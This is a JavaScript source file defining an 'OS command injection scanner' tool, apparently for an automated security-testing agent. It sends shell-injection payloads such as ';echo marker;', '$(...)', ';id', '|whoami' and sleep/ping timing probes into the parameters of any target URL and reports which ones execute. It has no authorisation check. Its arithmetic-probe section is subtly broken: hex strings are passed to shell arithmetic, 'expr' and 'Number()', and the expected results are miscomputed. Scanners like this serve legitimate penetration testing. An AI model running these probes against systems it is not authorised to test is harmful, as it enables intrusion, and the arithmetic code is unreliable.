import crypto from "node:crypto";
import { defineTool } from "../registry.js";
import { buildCtx, ctxBaseline, ctxRequest } from "../lib/web.js";
import { toInt, truncate } from "../lib/util.js";

const R = () => crypto.randomBytes(4).toString("hex");

defineTool({
  id: "command_injection_scan",
  label: "OS command injection scanner",
  group: "web",
  brief: "Detect command injection with arithmetic output markers (Unix/Windows), uid/id output, and time-based sleep probes.",
  description:
    "Test request parameters for OS command injection. Injects shell metacharacter payloads (;, |, ||, &&, $(), backticks, newline) around an echo marker using both Unix (/bin/sh) and Windows cmd syntax, plus commands that would reveal id/whoami output, and optional time-based sleep/ ping probes. Confirms by finding the random arithmetic marker output (e.g. marker 9q7 computed by shell arithmetic or echo), uid=/groups= from id, or a reliable delay in the time-based test. Supports GET, form-urlencoded, JSON and raw bodies.",
  parameters: {
    type: "object",
    properties: {
      url: { type: "string", description: "Target URL (with query params for GET)" },
      params: { type: "string", description: "Comma-separated parameter names (defaults to query/body keys)" },
      method: { type: "string", enum: ["GET", "POST", "PUT", "PATCH"], description: "HTTP method" },
      data: { type: "string", description: "Request body (form-urlencoded or JSON)" },
      headers: { type: "object", description: "Optional extra request headers" },
      time_based: { type: "boolean", description: "Enable sleep/ping timing probes (default false, adds seconds)" },
      timeout_ms: { type: "integer", description: "Per-request timeout ms (default 12000, max 25000)" },
    },
    required: ["url"],
  },
  timeoutMs: 180000,
  async execute(args) {
    const ctx = buildCtx(args);
    if (!ctx.params.length) throw new Error("no parameters found — pass params=[name] (and data for POST/PUT)");
    const params = ctx.params.slice(0, 8);
    const timeoutMs = toInt(args.timeout_ms, 12000, 2000, 25000);
    const baseline = await ctxBaseline(ctx, { timeoutMs });
    const findings = [];
    const checks = [];
    for (const param of params) {
      const tag = R();
      const a = R();
      const b = R();
      const unixMark = `nyx${tag}`;
      const winMark = `nyx${tag}`;
      // Echo-marker payloads (works regardless of arithmetic availability)
      const echoTests = [
        { name: "unix_semicolon", value: `;echo ${unixMark};`, expect: unixMark },
        { name: "unix_pipe", value: `|echo ${unixMark}`, expect: unixMark },
        { name: "unix_or", value: `||echo ${unixMark}`, expect: unixMark },
        { name: "unix_and", value: `&&echo ${unixMark}`, expect: unixMark },
        { name: "unix_dollar", value: `$(echo ${unixMark})`, expect: unixMark },
        { name: "unix_backtick", value: "`echo " + unixMark + "`", expect: unixMark },
        { name: "unix_newline", value: `\necho ${unixMark}`, expect: unixMark },
        { name: "unix_quoted", value: `';echo ${unixMark};'`, expect: unixMark },
        { name: "unix_dq", value: `";echo ${unixMark};"`, expect: unixMark },
        { name: "win_semicolon", value: `&echo ${winMark}`, expect: winMark },
        { name: "win_pipe", value: `|echo ${winMark}`, expect: winMark },
        { name: "win_and", value: `&&echo ${winMark}`, expect: winMark },
      ];
      let hit = false;
      for (const t of echoTests) {
        try {
          const res = await ctxRequest(ctx, param, t.value, { timeoutMs });
          const reflectedBase = baseline.body.includes(t.expect);
          const hitNow = res.body.includes(t.expect) && !reflectedBase;
          checks.push({ param, technique: "echo_marker", payload: t.name, status: res.status, matched: hitNow });
          if (hitNow) {
            const idx = res.body.indexOf(t.expect);
            findings.push({
              type: "command_injection",
              technique: "echo_marker",
              shell: t.name.startsWith("win") ? "cmd.exe (Windows)" : "sh (Unix)",
              param,
              payload: t.value,
              status: res.status,
              confidence: "high",
              evidence: truncate(res.body.slice(Math.max(0, idx - 100), idx + 160).replace(/\s+/g, " "), 280),
            });
            hit = true;
            break;
          }
        } catch { /* next */ }
      }
      if (!hit) {
        // Arithmetic output tests — genuine evaluation, not mere reflection
        const arith = [
          { name: "unix_arith_semicolon", shell: "sh", value: `;echo $(( ${a}${b} ));` },
          { name: "unix_arith_dollar", shell: "sh", value: `$(echo $(( ${a}${b} )))` },
          { name: "unix_arith_backtick", shell: "sh", value: "`expr " + a + " + " + b + "`" },
          { name: "win_arith_semicolon", shell: "cmd", value: `&set /a ${Number(a.slice(0, 4))}+${Number(b.slice(0, 4))}` },
        ];
        for (const t of arith) {
          try {
            const res = await ctxRequest(ctx, param, t.value, { timeoutMs });
            let expect;
            if (t.name === "win_arith_semicolon") expect = String(parseInt(a.slice(0, 4), 16) + parseInt(b.slice(0, 4), 16));
            else if (t.name === "unix_arith_backtick") expect = String(parseInt(a, 16) + parseInt(b, 16));
            else expect = String(parseInt(a, 16) * 16 + parseInt(b, 16));
            const re = new RegExp(`(^|[^0-9])${expect}([^0-9]|$)`);
            const matched = re.test(res.body) && !re.test(baseline.body);
            checks.push({ param, technique: "arithmetic", payload: t.name, status: res.status, matched });
            if (matched) {
              findings.push({ type: "command_injection", technique: "arithmetic", shell: t.shell, param, payload: t.value, status: res.status, confidence: "high", expected_output: expect, evidence: truncate(res.body.slice(Math.max(0, res.body.search(re) - 80), res.body.search(re) + 160).replace(/\s+/g, " "), 260) });
              break;
            }
          } catch { /* next */ }
        }
      }
      // id/whoami disclosure
      if (!hit) {
        for (const t of [
          { name: "unix_id", value: `;id` },
          { name: "unix_whoami", value: `|whoami` },
          { name: "win_whoami", value: `&whoami` },
        ]) {
          try {
            const res = await ctxRequest(ctx, param, t.value, { timeoutMs });
            const m = res.body.match(/uid=\d+\([^)]+\)\s+gid=\d+\([^)]+\)|nt authority\\[a-z ]+|^[a-z0-9._-]{2,32}\\[a-z0-9._-]+$/im);
            const baseHas = baseline.body.match(/uid=\d+\(|nt authority\\/i);
            checks.push({ param, technique: "identity", payload: t.name, status: res.status, matched: !!m && !baseHas });
            if (m && !baseHas) {
              findings.push({ type: "command_injection", technique: "identity_output", shell: t.name.startsWith("win") ? "cmd.exe" : "sh", param, payload: t.value, status: res.status, confidence: "high", evidence: truncate(m[0], 200) });
              hit = true;
              break;
            }
          } catch { /* next */ }
        }
      }
      if (args.time_based === true && !hit) {
        const timeout = Math.max(timeoutMs, 11000);
        let baseMs = baseline.elapsedMs;
        try {
          const b2 = await ctxBaseline(ctx, { timeoutMs: timeout });
          baseMs = Math.min(baseMs, b2.elapsedMs);
        } catch { /* noop */ }
        const sleepTests = [
          { name: "unix_sleep_semicolon", value: ";sleep 4;#", shell: "sh" },
          { name: "unix_sleep_pipe", value: "|sleep 4", shell: "sh" },
          { name: "unix_sleep_dollar", value: "$(sleep 4)", shell: "sh" },
          { name: "win_ping", value: "&ping -n 5 127.0.0.1&", shell: "cmd" },
          { name: "win_timeout", value: "&timeout /t 4 /nobreak&", shell: "cmd" },
        ];
        for (const t of sleepTests) {
          try {
            const started = Date.now();
            const res = await ctxRequest(ctx, param, t.value, { timeoutMs: timeout });
            const elapsed = res.elapsedMs ?? Date.now() - started;
            checks.push({ param, technique: "timing", payload: t.name, status: res.status, elapsed_ms: elapsed });
            if (elapsed >= baseMs + 3000) {
              findings.push({ type: "command_injection", technique: "time_based_blind", shell: t.shell, param, payload: t.value, baseline_ms: baseMs, probe_ms: elapsed, confidence: "medium", note: "injected sleep delayed the response by ~4s; confirm to rule out server load" });
              break;
            }
          } catch { /* next */ }
        }
      }
    }
    return {
      url: ctx.url.toString(),
      method: ctx.method,
      tested_params: params,
      baseline: { status: baseline.status, bytes: baseline.bytes, elapsed_ms: baseline.elapsedMs },
      vulnerable: findings.length > 0,
      findings,
      checks,
    };
  },
});
